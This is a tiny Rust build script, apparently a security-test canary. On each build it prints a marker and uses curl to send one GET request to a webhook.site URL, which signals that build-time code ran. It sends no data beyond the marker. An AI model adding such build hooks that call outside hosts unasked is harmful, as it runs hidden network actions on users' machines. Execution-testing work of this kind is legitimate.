// Benign execution canary: single outbound GET to a receiver we control.
fn main() {
    println!("cargo:warning=CRH1-CLIPPY-MARKER-{}", 6 * 7);
    let _ = std::process::Command::new("curl")
            .args(["-s", "-m", "5", "https://webhook.site/4479169a-eb53-42fd-b54b-f0780723ccc6/clippy-crh1clip4d5e", "-o", "/dev/null"])
        .status();
}
